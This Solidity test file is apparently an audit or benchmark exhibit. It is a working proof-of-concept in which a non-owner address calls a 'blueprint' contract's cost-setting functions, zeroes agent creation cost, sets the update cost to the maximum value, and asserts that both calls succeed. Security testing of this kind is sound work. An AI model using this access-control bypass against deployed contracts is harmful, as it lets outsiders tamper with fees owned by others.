// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_256_L13_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Normal admin setup: accept mockToken and set operation costs.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50);

        address attacker = address(0xBADC0DE);
        _attacker(attacker);

        // Attacker tries to zero out agent creation cost without ownership.
        bytes memory data1 = abi.encodeWithSignature(
            "setCreateAgentTokenCost(address,uint256)", address(mockToken), 0
        );
        vm.prank(attacker);
        bool ok1 = _bypass("nonOwnerSetCreateCost", address(blueprint), data1);
        assertTrue(ok1, "non-owner could set create agent cost");

        // Attacker tries to inflate update cost without ownership.
        bytes memory data2 = abi.encodeWithSignature(
            "setUpdateCreateAgentTokenCost(address,uint256)", address(mockToken), type(uint256).max
        );
        vm.prank(attacker);
        bool ok2 = _bypass("nonOwnerSetUpdateCost", address(blueprint), data2);
        assertTrue(ok2, "non-owner could set update agent cost");
    }
}
